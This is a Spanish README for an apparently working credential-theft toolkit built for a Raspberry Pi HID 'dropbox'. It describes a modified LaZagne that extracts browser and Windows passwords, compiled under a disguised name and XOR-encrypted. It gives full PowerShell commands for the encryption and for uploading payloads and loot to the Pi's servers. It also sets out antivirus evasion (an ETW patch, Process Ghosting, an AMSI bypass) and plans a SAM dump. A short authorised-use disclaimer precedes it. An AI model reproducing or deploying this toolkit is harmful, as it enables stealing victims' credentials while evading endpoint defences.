# zorua-kit

Toolkit de extracción de credenciales para el dropbox P4wnP1 (Raspberry Pi Zero 2W). Uso autorizado: laboratorio, equipos propios, OSCP, CTF.

## Estructura

```
lazagne/          LaZagne source modificado (Python 3.13, con fixes)
  laZagne.py      Entry point
  lazagne/        Paquete completo con módulos
chromelevator/    Info de ChromElevator (exes en la Pi, no en el repo por Defender)
deploy/           dropbox.ps1 (script que ejecuta el HID en la víctima)
build/            svcdata.spec (PyInstaller config para compilar LaZagne a exe)
```

## Fixes aplicados sobre LaZagne upstream

### 1. AES-256-CBC para Firefox 128+ (`lazagne/lazagne/softwares/browsers/mozilla.py`)
- `get_key()`: `yield key` sin truncar a 24 bytes (key4.db produce key de 32B)
- `decrypt()`: detecta AES-256-CBC por `len(iv)==16`, usa `AESModeOfOperationCBC(key[:32], iv)`
- **Verificado**: debug log confirma `pwd_found=2`, key=32B, cero errores (2026-11-27)

### 2. Import directo de Mozilla (`lazagne/lazagne/softwares/browsers/firefox_browsers.py`)
- Cambiado `soft_import` por `from lazagne.softwares.browsers.mozilla import Mozilla`
- PyInstaller no traza `importlib.import_module()` → sin esto, Firefox no entra en el exe

### 3. MD4 fallback (`lazagne/lazagne/config/DPAPI/masterkey.py`)
- Función `_md4(data)`: implementación pura Python (RFC 1320)
- Python 3.13 / OpenSSL 3.x eliminaron MD4 de hashlib

### 4. Debug logging (QUITAR antes de producción)
- `mozilla.py` tiene `_dbg_log()` que escribe a `%TEMP%\moz_debug.log`
- Útil para diagnosticar pero hay que quitarlo antes de desplegar

## Compilar LaZagne a exe

```powershell
# 1. Crear venv e instalar dependencias
python -m venv venv
.\venv\Scripts\Activate.ps1
pip install pyinstaller pyasn1 pywin32

# 2. Compilar (desde la carpeta build/)
cd build
pyinstaller --clean --noconfirm svcdata.spec

# 3. El exe sale en build/dist/svcdata.exe (~14.6 MB)
```

## Cifrar XOR y subir a la Pi

```powershell
# XOR encrypt (key: MSBCOPTS = 0x4D,0x53,0x42,0x43,0x4F,0x50,0x54,0x53)
$key = [byte[]]@(0x4D,0x53,0x42,0x43,0x4F,0x50,0x54,0x53)
$raw = [System.IO.File]::ReadAllBytes("build\dist\svcdata.exe")
$enc = [byte[]]::new($raw.Length)
for ($i = 0; $i -lt $raw.Length; $i++) { $enc[$i] = $raw[$i] -bxor $key[$i % $key.Length] }
[System.IO.File]::WriteAllBytes("svcdata.bin", $enc)

# Subir a la Pi (USB ethernet)
Invoke-RestMethod -Uri "http://172.16.0.1:8080/upload" -Method Post -InFile "svcdata.bin" -ContentType "application/octet-stream" -Headers @{"X-Filename"="svcdata.bin"}

# Mover en la Pi
ssh zorua@172.16.0.1 "cp /tmp/uploads/svcdata.bin /home/zorua/loot/svcdata.bin"
```

## Evasión de Defender

| Vector | Herramienta | Técnica de evasión |
|--------|-------------|-------------------|
| V5 | LaZagne (svcdata.exe) | ETW bypass (`EtwEventWrite` → `ret`) + ejecución desde disco efímero (descifrar → escribir → ejecutar → borrar) |
| V6 | ChromElevator (bcopts_x64.exe) | Process Ghosting (create temp → delete-pending → write PE → NtCreateSection → close → NtCreateProcessEx del section huérfano) |
| PS | dropbox.ps1 | AMSI bypass (reflection `amsiInitFailed` con char codes ofuscados) |

**Defender detecta**: `Bearfoos.B!ml`, `Commando.B!ml` (ML heurística), `PSWDump.MX!MTB` (firma). La exclusión de carpeta NO basta contra detección ML. En el dropbox real, el ETW bypass desactiva el pipeline de telemetría y Defender no ve la ejecución.

## Infraestructura Pi

- **Upload server**: `http://172.16.0.1:8080/upload` (POST, header `X-Filename`)
- **File server**: `http://172.16.0.1:8081/` (sirve dropbox.ps1 y binarios)
- **SSH**: `zorua@172.16.0.1` (key auth puede fallar, usar HTTP)
- **Servicios systemd**: `loot-upload.service`, `loot-fileserver.service` (Restart=always)

## Pendiente (2026-12-03)

1. Quitar debug logging de `mozilla.py` (`_dbg_log` y todas las llamadas)
2. Recompilar con `--noconsole` (en svcdata.spec: `console=False`)
3. Cifrar XOR → `svcdata.bin` y subir a Pi
4. Test end-to-end: ¿con ETW bypass, Firefox aparece en la salida?
5. Volcado SAM/SYSTEM (requiere admin/UAC — pendiente)
